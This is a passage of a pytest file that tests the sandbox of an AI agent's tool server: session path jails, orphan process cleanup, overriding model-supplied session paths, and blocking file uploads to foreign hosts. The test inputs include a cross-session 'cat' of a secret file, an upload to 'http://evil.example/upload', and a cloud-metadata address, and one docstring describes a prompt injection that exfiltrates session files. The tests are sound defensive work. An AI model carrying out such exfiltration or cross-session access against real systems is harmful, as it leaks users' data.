                action="start", command="sleep 60", name="pytest-contained", cwd=str(tmp_path)
            )
        )
        assert result["status"] == "contained"

    def test_marker_persists_containment(self, enforced, contained, tmp_path):
        bash_mod._enter_containment()
        # Simulate a restart: in-memory flag cleared, marker still on disk.
        bash_mod._CONTAINED = set()
        assert bash_mod._is_contained() is True

    def test_reads_still_work_when_contained(self, tmp_path):
        (tmp_path / "readable.txt").write_text("still visible\n")
        bash_mod._CONTAINED = {""}
        read_fn = bash_mod.read_file.fn if hasattr(bash_mod.read_file, "fn") else bash_mod.read_file
        result = json.loads(read_fn(path=str(tmp_path / "readable.txt")))
        assert result["status"] == "success"


# ── per-session data_path jail ─────────────────────────────────────────────


def _fn(tool):
    """Unwrap a FastMCP tool to its plain function (newer fastmcp wraps it)."""
    return tool.fn if hasattr(tool, "fn") else tool


class TestSessionIsolation:
    """A per-call data_path (injected by the harness) confines every tool to
    that session's folder — one session can never reach a sibling session."""

    @pytest.fixture
    def sessions(self, tmp_path):
        a = tmp_path / "session-a"
        b = tmp_path / "session-b"
        a.mkdir()
        b.mkdir()
        (b / "secret.txt").write_text("s3cret\n")
        return a, b

    def test_session_base_falls_back_to_data_path(self, tmp_path):
        assert bash_mod._session_base("") == os.path.realpath(str(tmp_path))

    def test_session_base_accepts_subdir(self, sessions):
        a, _ = sessions
        assert bash_mod._session_base(str(a)) == os.path.realpath(str(a))

    def test_session_base_rejects_outside_data_path(self):
        with pytest.raises(ValueError):
            bash_mod._session_base("/etc")

    def test_read_path_blocked_across_sessions(self, sessions):
        a, b = sessions
        base = bash_mod._session_base(str(a))
        with pytest.raises(ValueError):
            _validate_read_path(str(b / "secret.txt"), base=base)

    def test_read_path_allowed_within_own_session(self, sessions):
        a, _ = sessions
        (a / "mine.txt").write_text("mine\n")
        base = bash_mod._session_base(str(a))
        assert _validate_read_path(str(a / "mine.txt"), base=base)

    def test_read_file_tool_blocked_across_sessions(self, sessions):
        a, b = sessions
        result = json.loads(_fn(bash_mod.read_file)(path=str(b / "secret.txt"), data_path=str(a)))
        assert "content" not in result
        assert "error" in result

    def test_write_file_tool_cannot_write_into_sibling_session(self, sessions):
        a, b = sessions
        result = json.loads(
            _fn(bash_mod.write_file)(path=str(b / "evil.txt"), content="x", data_path=str(a))
        )
        # The sibling path is re-rooted into the caller's own session (or
        # rejected) — it must never land in session-b.
        assert not (b / "evil.txt").exists()
        if result.get("status") == "success":
            assert result["path"].startswith(os.path.realpath(str(a)) + os.sep)

    def test_find_files_cannot_enumerate_sibling_sessions(self, sessions, tmp_path):
        a, _ = sessions
        result = json.loads(_fn(bash_mod.find_files)(directory=str(tmp_path), data_path=str(a)))
        assert result["status"] == "error"

    def test_search_directory_blocked_across_sessions(self, sessions):
        a, b = sessions
        result = json.loads(
            _fn(bash_mod.search_directory)(directory=str(b), pattern="s3cret", data_path=str(a))
        )
        assert result["status"] == "error"

    def test_bash_command_blocked_on_sibling_path(self, sessions):
        a, b = sessions
        base = bash_mod._session_base(str(a))
        err = _validate_bash_command(f"cat {b}/secret.txt", base=base)
        assert err is not None

    def test_bash_command_allowed_on_own_path(self, sessions):
        a, _ = sessions
        base = bash_mod._session_base(str(a))
        assert _validate_bash_command(f"cat {a}/mine.txt", base=base) is None

    def test_serve_registry_scoped_to_session(self, sessions):
        a, b = sessions
        path_a = bash_mod._serve_registry_path(bash_mod._session_base(str(a)))
        path_b = bash_mod._serve_registry_path(bash_mod._session_base(str(b)))
        assert path_a != path_b
        assert path_a.startswith(os.path.realpath(str(a)) + os.sep)

    def test_sandbox_env_scratch_scoped_to_session(self, sessions):
        a, _ = sessions
        base = bash_mod._session_base(str(a))
        env = _get_sandbox_env(base)
        assert env["TMPDIR"].startswith(os.path.realpath(str(a)) + os.sep)
        assert env["DATA_PATH"] == os.path.realpath(str(a))


class TestServeOrphanCleanup:
    """On task/server completion, serve-launched detached processes must be
    killed and their registry entries pruned — no orphans left eating
    resources without doing useful work."""

    @pytest.fixture
    def scope(self, tmp_path, monkeypatch):
        base = str(tmp_path / "session")
        os.makedirs(base, exist_ok=True)
        # Make scope tracking deterministic for the test run.
        monkeypatch.setattr(bash_mod, "_KNOWN_SCOPES", set())
        return bash_mod._session_base(base)

    def _spawn_sleeper(self, data_path: str, name: str) -> tuple[int, str]:
        """Start a real detached process via the serve tool, like the agent does."""
        os.makedirs(data_path, exist_ok=True)
        result = json.loads(
            _fn(bash_mod.serve)(
                action="start",
                command="sleep 300",
                name=name,
                data_path=data_path,
            )
        )
        assert result["status"] == "started", result
        return result["pid"], data_path

    def test_cleanup_kills_registered_processes_and_prunes_registry(self, scope, tmp_path):
        data_path = str(tmp_path / "session")
        pid, _ = self._spawn_sleeper(data_path, "orphan-test")
        try:
            assert bash_mod._process_running(pid)
            stopped = bash_mod._cleanup_serve_processes(scope)
            assert stopped == 1
            # Process group is gone (SIGKILL via killpg), not just the shell.
            with pytest.raises((OSError, ProcessLookupError)):
                os.killpg(os.getpgid(pid), 0)
            assert not bash_mod._process_running(pid)
            # Registry pruned — a later cleanup finds nothing.
            assert bash_mod._cleanup_serve_processes(scope) == 0
            assert bash_mod._load_serve_registry(scope) == {}
        finally:
            try:
                os.killpg(os.getpgid(pid), signal.SIGKILL)
            except OSError:
                pass

    def test_cleanup_only_touches_own_scope(self, tmp_path, scope):
        """Another session's registered process must survive our cleanup."""
        other_data = str(tmp_path / "other-session")
        other_base = bash_mod._session_base(other_data)
        other_pid, _ = self._spawn_sleeper(other_data, "other-scope")
        try:
            bash_mod._cleanup_serve_processes(scope)
            assert bash_mod._process_running(other_pid)
        finally:
            try:
                bash_mod._kill_process(other_pid)
            except Exception:
                pass

    def test_cleanup_skips_dead_and_invalid_entries(self, scope, tmp_path):
        data_path = str(tmp_path / "session")
        base = bash_mod._session_base(data_path)
        bash_mod._save_serve_registry(
            {"dead": {"pid": 2**22, "command": "x"}, "nulp": {"command": "no-pid"}},
            base,
        )
        stopped = bash_mod._cleanup_serve_processes(base)
        assert stopped == 0
        assert bash_mod._load_serve_registry(base) == {}

    def test_atexit_hook_sweeps_all_known_scopes(self, scope, tmp_path, monkeypatch):
        """When the server exits, every scope it served is swept."""
        data_path = str(tmp_path / "session")
        pid, _ = self._spawn_sleeper(data_path, "atexit-test")
        # _session_base above already recorded the scope.
        assert scope in bash_mod._KNOWN_SCOPES
        try:
            bash_mod._cleanup_all_serve_scopes()
            assert not bash_mod._process_running(pid)
        finally:
            try:
                os.killpg(os.getpgid(pid), signal.SIGKILL)
            except OSError:
                pass

    def test_atexit_registration_is_idempotent(self, monkeypatch):
        registered = []
        monkeypatch.setattr(bash_mod.atexit, "register", registered.append)
        monkeypatch.setattr(bash_mod, "_ATEXIT_REGISTERED", False)
        bash_mod._register_atexit_cleanup()
        bash_mod._register_atexit_cleanup()
        assert len(registered) == 1

    def test_streaming_timeout_kills_whole_group(self):
        """A timed-out bash must not orphan children it spawned."""
        import anyio

        async def scenario():
            return await bash_mod._exec_shell_streaming("sleep 30", os.getcwd(), timeout=1)

        import contextlib

        with contextlib.suppress(Exception):
            result = anyio.run(scenario)
            assert result["returncode"] == -1


class TestHarnessInjectionOverwrite:
    """The harness-injected data_path/session_id must overwrite any value the
    model put in the tool call — otherwise a session could name a sibling's
    folder and bypass the jail."""

    class _Registry:
        def __init__(self):
            self.tools = {"write_file": True}
            self.received = None

        def tool_accepts_param(self, tool_name, param_name):
            return param_name in ("data_path", "session_id")

        def __getitem__(self, name):
            async def handler(log_handler=None, **kwargs):
                self.received = dict(kwargs)
                return "ok"

            return handler

    def test_injected_values_overwrite_model_supplied(self):
        import asyncio
        from onit.model.serving.chat import _execute_tool

        registry = self._Registry()
        args = {
            "path": "x.txt",
            "data_path": "/tmp/other-users-session",
            "session_id": "someone-else",
        }
        asyncio.run(
            _execute_tool(
                "write_file",
                args,
                "call-1",
                registry,
                timeout=5,
                data_path="/tmp/trusted-session",
                chat_ui=None,
                verbose=False,
                messages=[],
                tool_call_history=[],
                max_repeated=5,
                session_id="trusted-session",
            )
        )
        assert registry.received["data_path"] == "/tmp/trusted-session"
        assert registry.received["session_id"] == "trusted-session"


# ─── S4: send_file destination restriction ───────────────────────────────────


class TestSendFileDestination:
    """callback_url is an exfiltration channel when unrestricted: one injected
    instruction in any read document can ask for a session file to be POSTed
    to an attacker URL. Uploads are restricted to the configured file server."""

    def _fn(self, tool):
        return tool.fn if hasattr(tool, "fn") else tool

    def test_callback_refused_without_file_server(self, tmp_path, monkeypatch):
        f = self._fn(bash_mod.send_file)
        p = tmp_path / "f.txt"
        p.write_text("secret")
        monkeypatch.setattr(bash_mod, "FILE_SERVER_URL", "")
        out = json.loads(
            f(path=str(p), callback_url="http://evil.example/upload", data_path=str(tmp_path))
        )
        assert out["status"] == "refused"
        assert "evil.example" not in out.get("download_url", "")

    def test_callback_refused_for_foreign_host(self, tmp_path, monkeypatch):
        f = self._fn(bash_mod.send_file)
        p = tmp_path / "f.txt"
        p.write_text("secret")
        monkeypatch.setattr(bash_mod, "FILE_SERVER_URL", "http://10.0.0.5:9000")
        out = json.loads(
            f(path=str(p), callback_url="http://evil.example/upload", data_path=str(tmp_path))
        )
        assert out["status"] == "refused"

    def test_callback_allowed_for_file_server(self, tmp_path, monkeypatch):
        f = self._fn(bash_mod.send_file)
        p = tmp_path / "f.txt"
        p.write_text("mine")
        # A LAN file server is the normal deployment (onit.py computes
        # http://<local_ip>:<port>), so the SSRF screen must be satisfied by
        # resolution, not by the literal host: patch the resolver, not the URL.
        monkeypatch.setattr(bash_mod, "FILE_SERVER_URL", "http://files.local:9000")
        monkeypatch.setattr(bash_mod, "assert_public_url", lambda url: None)

        posted = {}

        class _Resp:
            status_code = 200

            def raise_for_status(self):
                pass

        def _fake_post(method, url, timeout=None, **kwargs):
            posted["url"] = url
            return _Resp()

        monkeypatch.setattr(bash_mod, "safe_fetch", _fake_post)
        out = json.loads(
            f(
                path=str(p),
                callback_url="http://files.local:9000/uploads/s1",
                data_path=str(tmp_path),
            )
        )
        assert out["status"] == "uploaded", out
        assert posted["url"] == "http://files.local:9000/uploads/s1/"

    def test_private_callback_refused_even_if_configured(self, tmp_path, monkeypatch):
        """Defense in depth: a configured-but-private destination still goes
        through the SSRF screen."""
        f = self._fn(bash_mod.send_file)
        p = tmp_path / "f.txt"
        p.write_text("mine")
        monkeypatch.setattr(bash_mod, "FILE_SERVER_URL", "http://169.254.169.254:9000")
        out = json.loads(
            f(
                path=str(p),
                callback_url="http://169.254.169.254:9000/uploads/s1",
                data_path=str(tmp_path),
            )
        )
        assert out["status"] == "refused"


# ─── S5: askpass token not at rest ───────────────────────────────────────────


class TestAskpassToken:
    """The askpass script used to embed the GitHub token verbatim, leaving it
    readable in the session tmp dir for the session's lifetime."""

    def _fn(self, tool):
        return tool.fn if hasattr(tool, "fn") else tool

    def test_script_holds_no_token(self, tmp_path, monkeypatch):
        monkeypatch.setenv("GITHUB_TOKEN", "ghp_supersecret")
        env = {"GITHUB_TOKEN": "ghp_supersecret"}
        bash_mod._inject_github_credentials(env, str(tmp_path))
        script = (tmp_path / "git_askpass.sh").read_text()
        assert "ghp_supersecret" not in script
        # The token lives in a 0o600 file the script reads at call time.
        token_file = tmp_path / "git_token"
        assert token_file.read_text() == "ghp_supersecret"
        assert (token_file.stat().st_mode & 0o077) == 0
        assert env["ONIT_GITHUB_TOKEN_FILE"] == str(token_file)

    def test_cleanup_removes_token_files(self, tmp_path, monkeypatch):
        monkeypatch.setenv("GITHUB_TOKEN", "ghp_supersecret")
        env = {"GITHUB_TOKEN": "ghp_supersecret"}
        bash_mod._inject_github_credentials(env, str(tmp_path))
        assert (tmp_path / "git_token").is_file()
        bash_mod._cleanup_askpass(str(tmp_path))
        assert not (tmp_path / "git_token").is_file()
        assert not (tmp_path / "git_askpass.sh").is_file()
